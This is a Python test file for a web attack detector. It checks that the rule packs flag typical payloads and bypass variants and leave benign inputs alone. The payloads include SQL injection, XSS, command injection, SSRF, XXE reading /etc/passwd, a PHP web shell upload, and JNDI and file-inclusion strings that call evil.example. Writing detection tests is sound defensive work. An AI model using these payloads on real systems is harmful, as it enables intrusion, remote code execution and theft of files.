"""各攻击类型的简单规则矩阵：覆盖典型载荷、常见绕过写法与正常输入误报。"""
from __future__ import annotations

import base64

from gateway.detector import RulesDetector
from gateway.normalize import normalize_request


def _request(value: str, *, location: str = "query") -> object:
    if location == "query":
        return normalize_request(
            request_id="r-simple", campaign_id="c-simple", lab_id="lab",
            method="GET", host="lab.local", path="/", query={"q": [value]},
            headers={}, body=b"", client_ip="127.0.0.1", timestamp="t",
        )
    if location == "json":
        return normalize_request(
            request_id="r-simple", campaign_id="c-simple", lab_id="lab",
            method="POST", host="lab.local", path="/",
            query={}, headers={"content-type": "application/json"},
            body=value.encode("utf-8"), client_ip="127.0.0.1", timestamp="t",
        )
    if location == "xml":
        return normalize_request(
            request_id="r-simple", campaign_id="c-simple", lab_id="lab",
            method="POST", host="lab.local", path="/",
            query={}, headers={"content-type": "application/xml"},
            body=value.encode("utf-8"), client_ip="127.0.0.1", timestamp="t",
        )
    if location == "cookie":
        return normalize_request(
            request_id="r-simple", campaign_id="c-simple", lab_id="lab",
            method="GET", host="lab.local", path="/", query={},
            headers={"cookie": f"uname={value}"},
            body=b"", client_ip="127.0.0.1", timestamp="t",
        )
    if location == "file-upload":
        boundary = "----artexBoundary"
        body = (
            f"--{boundary}\r\n"
            'Content-Disposition: form-data; name="uploaded"; filename="shell.php"\r\n'
            "Content-Type: image/jpeg\r\n\r\n"
            "<?php system($_GET['c']); ?>\r\n"
            f"--{boundary}--\r\n"
        ).encode("utf-8")
        return normalize_request(
            request_id="r-simple", campaign_id="c-simple", lab_id="lab",
            method="POST", host="lab.local", path="/", query={},
            headers={"content-type": f"multipart/form-data; boundary={boundary}"},
            body=body, client_ip="127.0.0.1", timestamp="t",
        )
    raise AssertionError(location)


SIMPLE_PAYLOADS = {
    "sqli": [
        ("query", "1' OR '1'='1' -- "),
        ("query", "1 || 1=1"),
        ("cookie", base64.b64encode(b"admin') OR ('1'='1'-- ").decode()),
    ],
    "xss": [
        ("query", "<script>alert(1)</script>"),
        ("query", "<img src=x onerror=alert(1)>"),
    ],
    "command_injection": [
        ("query", "127.0.0.1; id"),
        ("query", "$(whoami)"),
    ],
    "ssrf": [
        ("query", "http://127.0.0.1:8080/admin"),
        ("query", "http://0x7f000001/"),
        ("query", "http://2130706433/"),
        ("query", "http://[::ffff:127.0.0.1]/"),
        ("query", "//127.0.0.1/admin"),
    ],
    "xxe": [
        ("xml", '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>'),
    ],
    "path_traversal": [
        ("query", "../../../../etc/passwd"),
        ("query", "..%2f..%2fetc%2fpasswd"),
        ("query", "....\\\\....\\\\etc\\\\passwd"),
    ],
    "file_upload": [("file-upload", "")],
    "nosql": [
        ("json", '{"username":{"$ne":null},"password":{"$ne":null}}'),
        ("query", "' || '1'=='1"),
    ],
    "ssti": [
        ("query", "{{7*7}}"),
        ("query", "{php}echo 1{/php}"),
    ],
    "csrf": [
        ("json", '{"password_new":"NewPass123","password_conf":"NewPass123"}'),
        ("json", '{"new_email":"attacker@example.com"}'),
    ],
    "open_redirect": [
        ("json", '{"next":"https://evil.example/login"}'),
        ("json", '{"redirect":"//evil.example/path"}'),
        ("json", '{"return_url":"https://evil.example/%2f.."}'),
    ],
    "deserialization": [
        ("cookie", "rO0ABXNyABFqYXZhLnV0aWwuSGFzaFNldLpEhZWWuLc0AwAAeHB3DAAAAAI/QAAAAAAAAQ=="),
        ("query", 'O:8:"stdClass":1:{s:1:"a";s:1:"b";}'),
        ("cookie", "gASVCgAAAAAAAABdlCiMA2NtZKn0lC4="),
        ("json", '{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil.example:1389/Exploit"}'),
    ],
    "file_inclusion": [
        ("query", "php://filter/convert.base64-encode/resource=index.php"),
        ("json", '{"page":"http://evil.example/shell.txt"}'),
        ("query", "data://text/plain;base64,PD9waHAgc3lzdGVtKCJpZCIpOz8+"),
    ],
    "code_execution": [
        ("query", "${jndi:ldap://evil.example/a}"),
        ("json", '{"q":"%{(#_=\'multipart/form-data\')(#rt=@java.lang.Runtime@getRuntime())}"}'),
        ("query", "T(java.lang.Runtime).getRuntime().exec('id')"),
        ("query", "index/\\think\\app/invokefunction"),
    ],
}

BENIGN_VALUES = [
    "hello world",
    "1",
    "user@example.com",
    "https://example.com/search?q=apple",
    '{"webhook":"https://example.com/hook"}',
    "dGVzdA==",
]


def test_simple_payloads_are_detected_by_each_attack_rule_pack():
    detector = RulesDetector()
    for attack_type, cases in SIMPLE_PAYLOADS.items():
        for location, value in cases:
            result = detector.detect(_request(value, location=location))
            assert result.label == attack_type, (attack_type, value, result.hits)
            assert result.attack_type == attack_type
            assert result.scores[attack_type] >= 0.5
            assert attack_type in result.hits or result.hits, (attack_type, value)


def test_new_bypass_rules_have_expected_hits():
    detector = RulesDetector()

    logical_or = detector.detect(_request("1 || 1=1"))
    assert logical_or.label == "sqli"
    assert "logical_or" in logical_or.hits

    encoded = base64.b64encode(b"1' OR 1=1-- ").decode()
    b64 = detector.detect(_request(encoded, location="cookie"))
    assert b64.label == "sqli"
    assert "base64_encoded" in b64.hits

    ssrf = detector.detect(_request("http://0x7f000001/"))
    assert ssrf.label == "ssrf"
    assert "ssrf_obfuscated_loopback" in ssrf.hits

    traversal = detector.detect(_request("....\\\\....\\\\etc\\\\passwd"))
    assert traversal.label == "path_traversal"
    assert "traversal_obfuscated" in traversal.hits

    nosql = detector.detect(_request("' || '1'=='1", location="query"))
    assert nosql.label == "nosql"
    assert "nosql_query_tautology" in nosql.hits

    ssti = detector.detect(_request("{php}echo 1{/php}"))
    assert ssti.label == "ssti"
    assert "ssti_smarty_php_tag" in ssti.hits


def test_ssrf_ignores_benign_browser_referer_header():
    detector = RulesDetector()
    request = normalize_request(
        request_id="r-referer", campaign_id="c-simple", lab_id="lab",
        method="GET", host="172.22.160.1:8086",
        path="/static/admin/img/tooltag-add.svg", query={},
        headers={"referer": "http://172.22.160.1:8086/static/admin/css/base.css"},
        body=b"", client_ip="127.0.0.1", timestamp="t",
    )
    result = detector.detect(request)
    assert result.label == "benign", result.hits

    # 同为内网 URL，出现在真正的 URL 参数里仍应判定为 SSRF。
    attacker = _request("http://172.22.160.1:8086/static/admin/css/base.css")
    flagged = detector.detect(attacker)
    assert flagged.label == "ssrf"
    assert "ssrf_internal_http" in flagged.hits


def test_csrf_token_present_is_benign():
    detector = RulesDetector()
    body = '{"password_new":"NewPass123","password_conf":"NewPass123","csrf_token":"abc123"}'
    result = detector.detect(_request(body, location="json"))
    assert result.label == "benign", result.hits
    assert result.scores["csrf"] == 0.0


def test_benign_values_do_not_trigger_any_rule_pack():
    detector = RulesDetector()
    for value in BENIGN_VALUES:
        for location in ("query", "json", "xml"):
            result = detector.detect(_request(value, location=location))
            assert result.label == "benign", (value, location, result.hits)
            assert all(score == 0.0 for score in result.scores.values())
